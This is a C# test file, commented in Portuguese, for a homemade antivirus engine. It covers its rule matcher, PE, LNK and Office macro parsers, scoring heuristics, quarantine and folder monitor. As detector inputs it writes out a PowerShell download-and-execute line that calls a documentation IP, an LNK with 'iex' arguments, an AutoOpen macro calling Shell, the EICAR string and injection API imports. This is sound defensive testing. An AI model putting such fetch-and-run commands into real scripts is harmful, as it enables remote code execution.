using System.Buffers.Binary;
using System.Net;
using System.Security.Cryptography;
using System.Text;
using CataCarnica.Core.Scanning;
using CataCarnica.Core.Scanning.Proprio;

namespace CataCarnica.Tests;

/// <summary>Testes do motor próprio só com conteúdo benigno gerado em tempo de execução (nenhuma amostra de malware).</summary>
public sealed class MotorProprioTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "cc-motor-" + Guid.NewGuid().ToString("N"));

    public MotorProprioTests() => Directory.CreateDirectory(_dir);

    public void Dispose()
    {
        try
        {
            Directory.Delete(_dir, true);
        }
        catch (IOException)
        {
        }
    }

    private string Arquivo(string nome, byte[] conteudo)
    {
        var p = Path.Combine(_dir, nome);
        File.WriteAllBytes(p, conteudo);
        return p;
    }

    // EICAR montado em memória a partir de duas metades; nunca gravado em disco pelos testes.
    private static byte[] Eicar() => Encoding.ASCII.GetBytes("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*");

    private static readonly HashSet<string> Todas = new(StringComparer.Ordinal);

    // ---------- Aho-Corasick ----------
    [Fact]
    public void AhoCorasick_acha_padroes_que_cruzam_blocos()
    {
        var ac = AhoCorasick.Construir([Encoding.ASCII.GetBytes("abcd"), Encoding.ASCII.GetBytes("bc"), Encoding.ASCII.GetBytes("xyz")]);
        var dados = Encoding.ASCII.GetBytes("--abcd--xy" + "z--");
        var achados = new List<(int, long)>();
        var st = 0;
        for (var o = 0; o < dados.Length; o += 3)
        {
            st = ac.Alimentar(st, dados.AsSpan(o, Math.Min(3, dados.Length - o)), o, (id, fim) => achados.Add((id, fim)));
        }

        Assert.Contains((0, 5L), achados);
        Assert.Contains((1, 4L), achados);
        Assert.Contains((2, 10L), achados);
    }

    // ---------- Base de hashes ----------
    [Fact]
    public void Base_ccb_grava_busca_e_detecta_corrupcao()
    {
        var hs = MesclaHashes.OrdenarUnicos(Enumerable.Range(0, 5000).Select(i => Hash256.De(SHA256.HashData(BitConverter.GetBytes(i)))).Append(Hash256.De(SHA256.HashData(BitConverter.GetBytes(7)))));
        Assert.Equal(5000, hs.Length);
        var c = Path.Combine(_dir, "t.ccb");
        FormatoCcb.Gravar(c, hs, DateTimeOffset.FromUnixTimeSeconds(1_700_000_000), DateTimeOffset.UnixEpoch);
        Assert.Equal(64 + (5000 * 32), new FileInfo(c).Length);
        using (var b = LeitorBaseHashes.Abrir("teste", c))
        {
            Assert.Equal(5000, b.Quantidade);
            Assert.True(b.Contem(Hash256.De(SHA256.HashData(BitConverter.GetBytes(4999)))));
            Assert.False(b.Contem(Hash256.De(SHA256.HashData("x"u8))));
        }

        var bytes = File.ReadAllBytes(c);
        bytes[200] ^= 0xFF;
        File.WriteAllBytes(c, bytes);
        Assert.Throws<FormatoBaseException>(() => FormatoCcb.LerTudo(c, out _));
        File.WriteAllBytes(c, bytes[..^5]);
        Assert.Throws<FormatoBaseException>(() => LeitorBaseHashes.Abrir("teste", c));
    }

    [Fact]
    public void Lista_aceita_csv_e_txt_e_recusa_pagina_de_erro()
    {
        var h1 = Convert.ToHexStringLower(SHA256.HashData("a"u8));
        var h2 = Convert.ToHexStringLower(SHA256.HashData("b"u8));
        var csv = $"# comentário\n\"first_seen_utc\",\"sha256_hash\",\"md5_hash\"\n\"2026-11-26 10:00:00\",\"{h1}\",\"abc\"\n\"2026-11-26 10:01:00\",\"{h2}\",\"def\"\n";
        var l = LeitorListaHashes.Ler(new StringReader(csv));
        Assert.Equal(2, l.LinhasValidas);
        Assert.Null(l.Problema);
        Assert.NotNull(LeitorListaHashes.Ler(new StringReader("<html><body>Unauthorized</body></html>")).Problema);
        var muitasInvalidas = string.Join('\n', Enumerable.Repeat(h1, 50).Concat(Enumerable.Repeat("lixo", 2)));
        Assert.NotNull(LeitorListaHashes.Ler(new StringReader(muitasInvalidas)).Problema);
    }

    [Fact]
    public void Colecao_mescla_revoga_e_protege_contra_lista_truncada()
    {
        using var col = new ColecaoBasesHashes(_dir);
        var hs = Enumerable.Range(0, 100).Select(i => Hash256.De(SHA256.HashData(BitConverter.GetBytes(i)))).ToList();
        var agora = DateTimeOffset.UtcNow;
        col.Importar(ColecaoBasesHashes.FonteMalwareBazaar, new ListaHashesLida(hs.Take(60).ToList(), 60, 0, 0), agora, agora, substituir: true);
        col.Importar(ColecaoBasesHashes.FonteMalwareBazaar, new ListaHashesLida(hs.Skip(50).ToList(), 50, 0, 0), agora, agora, substituir: false,
            revogados: new HashSet<Hash256> { hs[0] });
        Assert.Equal(99, col.Estados(agora)[0].Quantidade);
        Assert.Null(col.Procurar(hs[0]));
        Assert.Equal(ColecaoBasesHashes.FonteMalwareBazaar, col.Procurar(hs[99])!.Value.Fonte);
        var ex = Assert.Throws<FormatoBaseException>(() =>
            col.Importar(ColecaoBasesHashes.FonteMalwareBazaar, new ListaHashesLida(hs.Take(10).ToList(), 10, 0, 0), agora, agora, substituir: true));
        Assert.Contains("20%", ex.Message, StringComparison.Ordinal);
        Assert.Equal(99, col.Estados(agora)[0].Quantidade);
    }

    // ---------- Regras ----------
    [Fact]
    public void Pacote_embutido_carrega()
    {
        var p = PacoteRegras.Embutido();
        Assert.True(p.Regras.Count >= 8);
        Assert.Contains(p.Regras, r => r.Id == "CC.Teste.EICAR" && r.Efeito == EfeitoRegra.Deteccao);
        Assert.All(p.Regras.Where(r => r.Efeito == EfeitoRegra.Pontos), r => Assert.False(string.IsNullOrEmpty(r.Familia)));
    }

    [Fact]
    public void Eicar_em_memoria_detectado_com_sufixo_permitido_e_nao_acima_de_128()
    {
        var p = PacoteRegras.Embutido();
        var e = Eicar();
        Assert.Contains(AvaliadorRegras.AvaliarMemoria(p, e, Todas), a => a.Regra.Id == "CC.Teste.EICAR");
        Assert.Contains(AvaliadorRegras.AvaliarMemoria(p, e.Concat("\r\n"u8.ToArray()).ToArray(), Todas), a => a.Regra.Id == "CC.Teste.EICAR");
        Assert.DoesNotContain(AvaliadorRegras.AvaliarMemoria(p, e.Concat(Enumerable.Repeat((byte)' ', 61)).ToArray(), Todas), a => a.Regra.Id == "CC.Teste.EICAR");
        Assert.DoesNotContain(AvaliadorRegras.AvaliarMemoria(p, e.Concat("x"u8.ToArray()).ToArray(), Todas), a => a.Regra.Id == "CC.Teste.EICAR");
    }

    [Fact]
    public void Regras_hex_com_curinga_palavra_wide_e_offset()
    {
        const string json = """
        { "formato": "cc-regras/1", "versao": "t", "regras": [
          { "id": "H", "efeito": "pontos", "pontos": 10, "familia": "f",
            "strings": [ { "id": "h", "hex": "4D 5A 90 ?? 03 00", "offset": { "max": 0 } } ] },
          { "id": "P", "efeito": "pontos", "pontos": 10, "familia": "f",
            "strings": [ { "id": "p", "texto": "IEX", "nocase": true, "palavra": true } ] },
          { "id": "W", "efeito": "pontos", "pontos": 10, "familia": "f", "alvo": ["pe"],
            "strings": [ { "id": "w", "texto": "segredo", "wide": true } ] }
        ] }
        """;
        var p = PacoteRegras.Carregar(json);
        IEnumerable<string> Ids(byte[] d, params string[] cat) => AvaliadorRegras.AvaliarMemoria(p, d, new HashSet<string>(cat)).Select(a => a.Regra.Id);
        Assert.Contains("H", Ids([0x4D, 0x5A, 0x90, 0x7F, 0x03, 0x00, 0x00]));
        Assert.DoesNotContain("H", Ids([0x4D, 0x5A, 0x90, 0x7F, 0x04, 0x00, 0x00]));
        Assert.DoesNotContain("H", Ids([0x00, 0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00]));
        Assert.Contains("P", Ids("x = iex(y)"u8.ToArray()));
        Assert.DoesNotContain("P", Ids("complexo"u8.ToArray()));
        Assert.Contains("W", Ids(Encoding.Unicode.GetBytes("um segredo aqui"), "pe"));
        Assert.DoesNotContain("W", Ids(Encoding.Unicode.GetBytes("um segredo aqui"), "texto"));
    }

    [Theory]
    [InlineData("""{ "formato": "cc-regras/1", "regras": [ { "id": "A", "efeito": "pontos", "pontos": 5, "familia": "f", "strings": [ { "id": "s", "hex": "4D ?? 5A" } ] } ] }""", "âncora")]
    [InlineData("""{ "formato": "cc-regras/1", "regras": [ { "id": "A", "efeito": "pontos", "pontos": 5, "familia": "f", "strings": [ { "id": "s", "hex": "4D5" } ] } ] }""", "ímpar")]
    [InlineData("""{ "formato": "cc-regras/1", "regras": [ { "id": "A", "efeito": "pontos", "pontos": 5, "familia": "f", "strings": [ { "id": "s", "texto": "abcd" } ], "condicao": { "tipo": "all", "de": ["z"] } } ] }""", "inexistente")]
    [InlineData("""{ "formato": "outro", "regras": [] }""", "Formato")]
    public void Regras_invalidas_sao_recusadas(string json, string trecho)
    {
        var ex = Assert.Throws<FormatoRegrasException>(() => PacoteRegras.Carregar(json));
        Assert.Contains(trecho, ex.Message, StringComparison.Ordinal);
    }

    // ---------- PE ----------
    private static byte[] CriarPe(string nomeSecao2, bool rwx, bool aleatorio, uint ep, params string[] importacoes)
    {
        var pe = new byte[0x3400];
        pe[0] = (byte)'M';
        pe[1] = (byte)'Z';
        BinaryPrimitives.WriteInt32LittleEndian(pe.AsSpan(0x3C), 0x80);
        "PE\0\0"u8.CopyTo(pe.AsSpan(0x80));
        BinaryPrimitives.WriteUInt16LittleEndian(pe.AsSpan(0x84), 0x8664);
        BinaryPrimitives.WriteUInt16LittleEndian(pe.AsSpan(0x86), 3);
        BinaryPrimitives.WriteUInt16LittleEndian(pe.AsSpan(0x94), 0xF0);
        BinaryPrimitives.WriteUInt16LittleEndian(pe.AsSpan(0x96), 0x22);
        const int opt = 0x98;
        BinaryPrimitives.WriteUInt16LittleEndian(pe.AsSpan(opt), 0x20B);
        BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(opt + 16), ep);
        BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(opt + 108), 16);
        BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(opt + 112 + 8), 0x4000); // diretório de importação
        BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(opt + 112 + 12), 40);
        var tab = opt + 0xF0;
        void Sec(int i, string nome, uint va, uint ptr, uint car)
        {
            var at = tab + (i * 40);
            Encoding.ASCII.GetBytes(nome).CopyTo(pe, at);
            BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(at + 8), 0x1000);
            BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(at + 12), va);
            BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(at + 16), 0x1000);
            BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(at + 20), ptr);
            BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(at + 36), car);
        }

        Sec(0, ".text", 0x1000, 0x400, 0x6000_0020);
        Sec(1, nomeSecao2, 0x2000, 0x1400, rwx ? 0xE000_0080 : 0x6000_0020);
        Sec(2, ".idata", 0x4000, 0x2400, 0xC000_0040);
        if (aleatorio)
        {
            new Random(42).NextBytes(pe.AsSpan(0x1400, 0x1000));
        }

        // .idata (RVA 0x4000 → arquivo 0x2400): 1 descritor + terminador, nome da DLL, thunks e nomes
        const int idata = 0x2400;
        BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(idata), 0x4100);
        BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(idata + 12), 0x4080);
        BinaryPrimitives.WriteUInt32LittleEndian(pe.AsSpan(idata + 16), 0x4100);
        "kernel32.dll\0"u8.CopyTo(pe.AsSpan(idata + 0x80));
        for (var i = 0; i < importacoes.Length; i++)
        {
            var rvaNome = 0x4200u + (uint)(i * 0x40);
            BinaryPrimitives.WriteUInt64LittleEndian(pe.AsSpan(idata + 0x100 + (i * 8)), rvaNome);
            Encoding.ASCII.GetBytes(importacoes[i] + "\0").CopyTo(pe, idata + (int)(rvaNome - 0x4000) + 2);
        }

        return pe;
    }

    private static readonly string[] Injecao = ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "OpenProcess"];

    [Fact]
    public void Parser_pe_le_secoes_importacoes_e_ponto_de_entrada()
    {
        var info = ParserPe.Ler(new FonteMemoria(CriarPe("UPX0", true, true, 0x2000, Injecao)))!;
        Assert.Equal(3, info.Secoes.Count);
        Assert.Equal("UPX0", info.SecaoDoPontoEntrada!.Nome);
        Assert.True(info.Secoes[1].Executavel && info.Secoes[1].Gravavel);
        Assert.Equal(Injecao, info.Importacoes);
        Assert.Equal(1, info.Dlls);
        Assert.Equal(0, info.Overlay(0x3400));
    }

    [Fact]
    public void Parser_pe_malformado_nao_lanca()
    {
        var pe = CriarPe(".data", false, false, 0x1000);
        Assert.Null(ParserPe.Ler(new FonteMemoria(pe.AsMemory(0, 0x30))));
        var ruim = (byte[])pe.Clone();
        BinaryPrimitives.WriteInt32LittleEndian(ruim.AsSpan(0x3C), 0x7FFF_FFF0);
        Assert.NotEmpty(ParserPe.Ler(new FonteMemoria(ruim))!.Problemas);
        var muitas = (byte[])pe.Clone();
        BinaryPrimitives.WriteUInt16LittleEndian(muitas.AsSpan(0x86), 500);
        Assert.NotEmpty(ParserPe.Ler(new FonteMemoria(muitas))!.Problemas);
        var truncado = pe[..0x200];
        Assert.NotNull(ParserPe.Ler(new FonteMemoria(truncado)));
    }

    [Fact]
    public void Heuristica_pe_soma_familias_com_teto_e_exige_duas_familias()
    {
        var pe = CriarPe("UPX0", true, true, 0x2000, Injecao);
        var f = new FonteMemoria(pe);
        var sinais = HeuristicaPe.Avaliar(ParserPe.Ler(f)!, f, instalador: false);
        Assert.Contains(sinais, s => s.Id == "PE01");
        Assert.Contains(sinais, s => s.Id == "PE02");
        Assert.Contains(sinais, s => s.Id == "PE03");
        Assert.Contains(sinais, s => s.Id == "PE07");
        var av = PontuacaoHeuristica.Avaliar(sinais, ResultadoAssinatura.NaoVerificada);
        Assert.Equal(35 + 20 + 25, av.Pontos);
        Assert.True(av.Suspeito);

        var assinado = PontuacaoHeuristica.Avaliar(sinais, new ResultadoAssinatura(EstadoAssinatura.Valida, "Empresa Teste", "ok"));
        Assert.Equal(32, assinado.Pontos);
        Assert.False(assinado.Suspeito);

        var umaFamilia = PontuacaoHeuristica.Avaliar(
            [new("A", "empacotamento", 40, ""), new("B", "empacotamento", 40, ""), new("C", "empacotamento", 40, "")], ResultadoAssinatura.NaoVerificada);
        Assert.Equal(40, umaFamilia.Pontos);
        Assert.False(umaFamilia.Suspeito);
    }

    // ---------- Scripts, LNK, Office ----------
    [Fact]
    public void Script_codificado_e_normalizacao()
    {
        var b64 = Convert.ToBase64String(Encoding.Unicode.GetBytes(string.Concat(Enumerable.Repeat("Write-Output 'oi'; ", 12))));
        Assert.True(b64.Length >= 200);
        var t = $"powershell.exe -NoP -enc {b64}";
        Assert.StartsWith("Write-Output", HeuristicaScript.ComandoCodificado(t), StringComparison.Ordinal);
        Assert.Contains(HeuristicaScript.Avaliar(t), s => s.Id == "SC02");
        Assert.Null(HeuristicaScript.ComandoCodificado("dir -e curto"));
        Assert.Equal("Invoke-Expression", HeuristicaScript.Normalizar("In`vo^ke-\"+\"Expression"));
    }

    [Fact]
    public void Regras_de_script_pontuam_por_familia()
    {
        var p = PacoteRegras.Embutido();
        var texto = HeuristicaScript.Normalizar("$x = 'a'; powershell -w hidden -nop -c \"Write-Host oi\"");
        var acertos = AvaliadorRegras.AvaliarMemoria(p, Encoding.UTF8.GetBytes(texto), new HashSet<string> { "ps1", "script" });
        Assert.Contains(acertos, a => a.Regra.Id == "CC.Script.PS.Oculto");
        Assert.DoesNotContain(acertos, a => a.Regra.Efeito == EfeitoRegra.Deteccao);
    }

    private static byte[] CriarLnk(string alvo, string argumentos, string icone)
    {
        var ms = new MemoryStream();
        var cab = new byte[76];
        BinaryPrimitives.WriteUInt32LittleEndian(cab, 0x4C);
        new byte[] { 0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46 }.CopyTo(cab, 4);
        BinaryPrimitives.WriteUInt32LittleEndian(cab.AsSpan(20), 0x2 | 0x20 | 0x40 | 0x80); // LinkInfo, Arguments, IconLocation, Unicode
        ms.Write(cab);
        var caminho = Encoding.Latin1.GetBytes(alvo + "\0");
        var info = new byte[28 + caminho.Length];
        BinaryPrimitives.WriteUInt32LittleEndian(info, (uint)info.Length);
        BinaryPrimitives.WriteUInt32LittleEndian(info.AsSpan(4), 28);
        BinaryPrimitives.WriteUInt32LittleEndian(info.AsSpan(8), 1);
        BinaryPrimitives.WriteUInt32LittleEndian(info.AsSpan(16), 28);
        caminho.CopyTo(info, 28);
        ms.Write(info);
        foreach (var s in new[] { argumentos, icone })
        {
            var b = new byte[2];
            BinaryPrimitives.WriteUInt16LittleEndian(b, (ushort)s.Length);
            ms.Write(b);
            ms.Write(Encoding.Unicode.GetBytes(s));
        }

        return ms.ToArray();
    }

    [Fact]
    public void Lnk_le_alvo_argumentos_e_icone()
    {
        var lnk = HeuristicaLnk.Ler(CriarLnk(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "-nop -c iex (gc x)", @"C:\Windows\System32\shell32.dll,1"))!;
        Assert.EndsWith("powershell.exe", lnk.Alvo, StringComparison.Ordinal);
        Assert.Equal("-nop -c iex (gc x)", lnk.Argumentos);
        var s = HeuristicaLnk.Avaliar(lnk);
        Assert.Contains(s, x => x.Id == "LN01");
        Assert.Contains(s, x => x.Id == "LN02");
        Assert.Empty(HeuristicaLnk.Avaliar(HeuristicaLnk.Ler(CriarLnk(@"C:\Program Files\App\app.exe", "--perfil 1", @"C:\Program Files\App\app.exe,0"))!));
    }

    [Fact]
    public void Ovba_descomprime_literais_e_copia()
    {
        // "abc" literal + cópia (offset 3, tamanho 6) = "abcabcabc"
        byte[] chunk = [0x08, (byte)'a', (byte)'b', (byte)'c', 0x03, 0x20];
        var cab = (ushort)(0xB000 | (chunk.Length + 2 - 3));
        var cont = new byte[] { 0x01, (byte)cab, (byte)(cab >> 8) }.Concat(chunk).ToArray();
        Assert.Equal("abcabcabc", HeuristicaOffice.Descomprimir(cont));

        var fonte = "Attribute VB_Name = \"M\"\r\nSub AutoOpen()\r\nShell \"calc\"\r\nEnd Sub\r\n";
        var bytes = Encoding.ASCII.GetBytes(fonte);
        var corpo = new List<byte>();
        for (var i = 0; i < bytes.Length; i += 8)
        {
            corpo.Add(0x00);
            corpo.AddRange(bytes.Skip(i).Take(8));
        }

        var h = (ushort)(0xB000 | (corpo.Count + 2 - 3));
        var vba = new byte[] { 0xAA, 0x01, (byte)h, (byte)(h >> 8) }.Concat(corpo).Concat(new byte[] { 0, 0 }).ToArray();
        var codigo = HeuristicaOffice.ExtrairCodigoVba(vba);
        Assert.Contains("Sub AutoOpen()", codigo, StringComparison.Ordinal);
        Assert.Contains(AvaliadorRegras.AvaliarMemoria(PacoteRegras.Embutido(), Encoding.UTF8.GetBytes(codigo), new HashSet<string> { "vba" }),
            a => a.Regra.Id == "CC.Macro.AutoExecShell");
    }

    [Theory]
    [InlineData("fatura.pdf.exe", true)]
    [InlineData("foto.jpg.scr", true)]
    [InlineData("relatório\u202Efdp.exe", true)]
    [InlineData("instalador.exe", false)]
    [InlineData("notas.pdf", false)]
    public void Nome_enganoso(string nome, bool esperado) => Assert.Equal(esperado, HeuristicaNome.Engano(nome) is not null);

    // ---------- Motor completo (arquivos benignos em pasta temporária) ----------
    private sealed class AssinaturaMicrosoft : IVerificadorAssinatura
    {
        public ResultadoAssinatura Verificar(string caminho) => new(EstadoAssinatura.Valida, "Microsoft Windows", "Válida");
    }

    private sealed class AssinaturaRiot : IVerificadorAssinatura
    {
        public ResultadoAssinatura Verificar(string caminho) => new(EstadoAssinatura.Valida, "Riot Games, Inc.", "Válida");
    }

    private sealed class AssinaturaFixa(EstadoAssinatura e) : IVerificadorAssinatura
    {
        public ResultadoAssinatura Verificar(string caminho) => new(e, e == EstadoAssinatura.Valida ? "Fornecedor Teste" : null, e.ToString());
    }

    [Fact]
    public async Task Codigo_fonte_e_documento_que_citam_tecnicas_nao_sao_suspeitos()
    {
        // 0.1.18: o código do próprio antivírus (.cs, .py, .md) citava "iex", "DownloadString" e "FromBase64String" e virou "Parece suspeito".
        const string texto = "if (c.Contains(\"downloadstring\") || c.Contains(\"iex\")) { /* frombase64string + iex */ }\r\n";
        var fonte = Arquivo("Programas.cs", Encoding.UTF8.GetBytes(texto));
        var doc = Arquivo("V-antivirus-proprio.md", Encoding.UTF8.GetBytes("Exemplo: IEX (New-Object Net.WebClient).DownloadString(...) e [Convert]::FromBase64String\r\n"));
        var script = Arquivo("baixa.ps1", Encoding.UTF8.GetBytes("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a'); [Convert]::FromBase64String($x) | iex\r\n"));
        var motor = new MotorProprio(PacoteRegras.Embutido(), null, new AssinaturaFixa(EstadoAssinatura.Falha), null, new OpcoesMotorProprio { Paralelismo = 1 });
        var r = (await motor.VarrerAsync([fonte, doc, script], null, CancellationToken.None)).Itens.ToDictionary(i => Path.GetFileName(i.Caminho));
        Assert.Equal(EstadoItem.SemDeteccaoLocal, r["Programas.cs"].Estado);
        Assert.Equal(EstadoItem.SemDeteccaoLocal, r["V-antivirus-proprio.md"].Estado);
        Assert.Equal(EstadoItem.Suspeito, r["baixa.ps1"].Estado);
    }

    [Fact]
    public void Falha_na_assinatura_nao_vira_arquivo_nao_lido()
    {
        var dll = Arquivo("SketchUpAPI.dll", CriarPe(".data", false, false, 0x1000, "GetTickCount", "Sleep"));
        var motor = new MotorProprio(PacoteRegras.Embutido(), null, new AssinaturaFixa(EstadoAssinatura.Falha), null);
        Assert.Equal(EstadoItem.SemDeteccaoLocal, motor.Analisar(dll, CancellationToken.None).Estado);
    }

    [Fact]
    public async Task Motor_classifica_benigno_hash_listado_suspeito_e_conflito()
    {
        var benigno = Arquivo("leia-me.txt", Encoding.UTF8.GetBytes("Só um texto comum.\r\n"));
        var listado = Arquivo("listado.bin", Encoding.UTF8.GetBytes("conteúdo sintético listado na base de teste"));
        var suspeito = Arquivo("ferramenta.bin", CriarPe("UPX0", true, true, 0x2000, Injecao));
        var tranquilo = Arquivo("app.bin", CriarPe(".data", false, false, 0x1000, "GetTickCount", "Sleep"));
        using var bases = new ColecaoBasesHashes(Path.Combine(_dir, "bases"));
        var hashListado = Hash256.De(SHA256.HashData(File.ReadAllBytes(listado)));
        bases.Importar(ColecaoBasesHashes.FonteUsuario, new ListaHashesLida([hashListado], 1, 0, 0), DateTimeOffset.UtcNow, DateTimeOffset.UtcNow, false);
        var motor = new MotorProprio(PacoteRegras.Embutido(), bases, null, null, new OpcoesMotorProprio { Paralelismo = 2 });
        var r = await motor.VarrerAsync([benigno, listado, suspeito, tranquilo], null, CancellationToken.None);
        Assert.False(r.Cancelado);
        var porNome = r.Itens.ToDictionary(i => Path.GetFileName(i.Caminho));
        Assert.Equal(EstadoItem.SemDeteccaoLocal, porNome["leia-me.txt"].Estado);
        Assert.Equal(EstadoItem.DeteccaoLocal, porNome["listado.bin"].Estado);
        Assert.Equal(EstadoItem.Suspeito, porNome["ferramenta.bin"].Estado);
        Assert.Equal(EstadoItem.SemDeteccaoLocal, porNome["app.bin"].Estado);
        Assert.Equal(hashListado.Hex, porNome["listado.bin"].Sha256);
        Assert.Contains(porNome["ferramenta.bin"].PorMotor!, a => a.Motor == "Heurística" && a.Veredito == VereditoMotor.Suspeito && a.Pontos == 80);

        // Hash listado + assinatura válida de outra empresa = suspeito (certificado roubado ou erro da lista), nunca "vírus conhecido"
        var hashPe = Hash256.De(SHA256.HashData(File.ReadAllBytes(tranquilo)));
        bases.Importar(ColecaoBasesHashes.FonteUsuario, new ListaHashesLida([hashPe], 1, 0, 0), DateTimeOffset.UtcNow, DateTimeOffset.UtcNow, false);
        var comAssinatura = new MotorProprio(PacoteRegras.Embutido(), bases, new AssinaturaFixa(EstadoAssinatura.Valida), null);
        var c = comAssinatura.Analisar(tranquilo, CancellationToken.None);
        Assert.Equal(EstadoItem.Suspeito, c.Estado);
        Assert.Contains("assinatura válida de Fornecedor Teste", c.Motivo, StringComparison.Ordinal);

        // Arquivo da Microsoft na lista (ex.: cmstp.exe no ThreatFox) = limpo
        var ms = new MotorProprio(PacoteRegras.Embutido(), bases, new AssinaturaMicrosoft(), null).Analisar(tranquilo, CancellationToken.None);
        Assert.Equal(EstadoItem.SemDeteccaoLocal, ms.Estado);
        Assert.True(CataCarnica.Core.Simples.VerificacaoCompleta.Ignorar(@"C:\Windows\WinSxS\amd64_x\cmstp.exe", null));
        Assert.True(CataCarnica.Core.Simples.VerificacaoCompleta.Ignorar(@"C:\Windows\System32\config\SAM", null));
        Assert.False(CataCarnica.Core.Simples.VerificacaoCompleta.Ignorar(@"C:\Windows\System32\cmstp.exe", null));

        // Antitrapaça assinado pela empresa dele (aqui, na lista e com cara de suspeito): o app não mexe (03/12)
        var pastaVanguard = Directory.CreateDirectory(Path.Combine(Path.GetDirectoryName(tranquilo)!, "Riot Vanguard")).FullName;
        var vgcListado = Path.Combine(pastaVanguard, "vgc.exe");
        File.Copy(tranquilo, vgcListado, true);
        var vgcSuspeito = Path.Combine(pastaVanguard, "vgk.sys");
        File.Copy(suspeito, vgcSuspeito, true);
        var riot = new MotorProprio(PacoteRegras.Embutido(), bases, new AssinaturaRiot(), null);
        Assert.Equal(EstadoItem.SemDeteccaoLocal, riot.Analisar(vgcListado, CancellationToken.None).Estado);
        Assert.Contains("Antitrapaça (Riot Vanguard)", riot.Analisar(vgcSuspeito, CancellationToken.None).Motivo, StringComparison.Ordinal);

        // Catálogo do Windows dispensa a heurística
        var cat = new MotorProprio(PacoteRegras.Embutido(), null, new AssinaturaFixa(EstadoAssinatura.CatalogoWindows), null).Analisar(suspeito, CancellationToken.None);
        Assert.Equal(EstadoItem.SemDeteccaoLocal, cat.Estado);

        var resumo = ResumoVarredura.Calcular(MotorProprio.NomeMotor, MotorProprio.Versao, null, EstadoBase.Atualizada, 4, [], r);
        Assert.Equal(1, resumo.Suspeitos);
        Assert.Equal(4, resumo.Verificados);
    }

    [Fact]
    public void Motor_respeita_limite_de_tamanho_e_arquivo_ausente()
    {
        var grande = Arquivo("grande.bin", new byte[4096]);
        var motor = new MotorProprio(PacoteRegras.Embutido(), null, null, null, new OpcoesMotorProprio { LimiteHash = 1024, LimiteConteudo = 512 });
        Assert.Equal(EstadoItem.Ignorado, motor.Analisar(grande, CancellationToken.None).Estado);
        Assert.Equal(EstadoItem.Falha, motor.Analisar(Path.Combine(_dir, "nao-existe.bin"), CancellationToken.None).Estado);
        var medio = new MotorProprio(PacoteRegras.Embutido(), null, null, null, new OpcoesMotorProprio { LimiteHash = 8192, LimiteConteudo = 512 }).Analisar(grande, CancellationToken.None);
        Assert.Contains(medio.PorMotor!, a => a.Motor == "Conteúdo" && a.Veredito == VereditoMotor.Ignorado);
    }

    // ---------- Quarentena ----------
    private sealed class ProtetorXor : IProtetorChave
    {
        public byte[] Proteger(byte[] claro) => claro.Select(b => (byte)(b ^ 0x5A)).ToArray();

        public byte[] Desproteger(byte[] protegido) => Proteger(protegido);
    }

    [Fact]
    public void Quarentena_ida_e_volta_confere_hash_e_nao_sobrescreve()
    {
        var conteudo = new byte[(Quarentena.TamanhoBloco * 2) + 123];
        new Random(1).NextBytes(conteudo);
        var alvo = Arquivo("item.bin", conteudo);
        var sha = Convert.ToHexStringLower(SHA256.HashData(conteudo));
        var q = new Quarentena(Path.Combine(_dir, "q"), new ProtetorXor());

        Assert.False(q.Mover(alvo, new string('0', 64), "teste", "motivo").Sucesso);
        Assert.True(File.Exists(alvo));

        var r = q.Mover(alvo, sha, "CataCarniça", "teste");
        Assert.True(r.Sucesso, r.Mensagem);
        Assert.False(File.Exists(alvo));
        var item = Assert.Single(q.Listar());
        Assert.Equal(conteudo.Length, item.Tamanho);
        var cifrado = File.ReadAllBytes(Path.Combine(_dir, "q", item.Id.ToString("N"), "dados.ccq"));
        Assert.Equal(-1, cifrado.AsSpan().IndexOf(conteudo.AsSpan(0, 64)));

        File.WriteAllText(alvo, "outro arquivo com o mesmo nome");
        var rest = q.Restaurar(item.Id);
        Assert.True(rest.Sucesso, rest.Mensagem);
        Assert.EndsWith("item (restaurado).bin", rest.Caminho, StringComparison.Ordinal);
        Assert.Equal(conteudo, File.ReadAllBytes(rest.Caminho!));
        Assert.Empty(q.Listar());
    }

    [Fact]
    public void Quarentena_vazia_e_exclusao()
    {
        var alvo = Arquivo("vazio.txt", []);
        var q = new Quarentena(Path.Combine(_dir, "q2"), new ProtetorXor());
        Assert.True(q.Mover(alvo, Convert.ToHexStringLower(SHA256.HashData(Array.Empty<byte>())), "m", "x").Sucesso);
        var item = Assert.Single(q.Listar());
        Assert.True(q.Excluir(item.Id).Sucesso);
        Assert.Empty(q.Listar());
    }

    // ---------- Monitor ----------
    [Fact]
    public async Task Monitor_entrega_arquivo_depois_de_estabilizar_e_ignora_temporarios()
    {
        var pasta = Path.Combine(_dir, "mon");
        Directory.CreateDirectory(pasta);
        var recebidos = new List<string>();
        var sinal = new TaskCompletionSource();
        using var m = new MonitorPastas([new PastaMonitorada(pasta, false)], (c, _) =>
        {
            lock (recebidos)
            {
                recebidos.Add(Path.GetFileName(c));
            }

            sinal.TrySetResult();
            return Task.CompletedTask;
        }, debounce: TimeSpan.FromMilliseconds(200));
        m.Iniciar();
        await File.WriteAllTextAsync(Path.Combine(pasta, "baixando.crdownload"), "x");
        await File.WriteAllTextAsync(Path.Combine(pasta, "pronto.txt"), "conteúdo");
        var fim = await Task.WhenAny(sinal.Task, Task.Delay(TimeSpan.FromSeconds(20)));
        Assert.Same(sinal.Task, fim);
        lock (recebidos)
        {
            Assert.Contains("pronto.txt", recebidos);
            Assert.DoesNotContain("baixando.crdownload", recebidos);
        }
    }

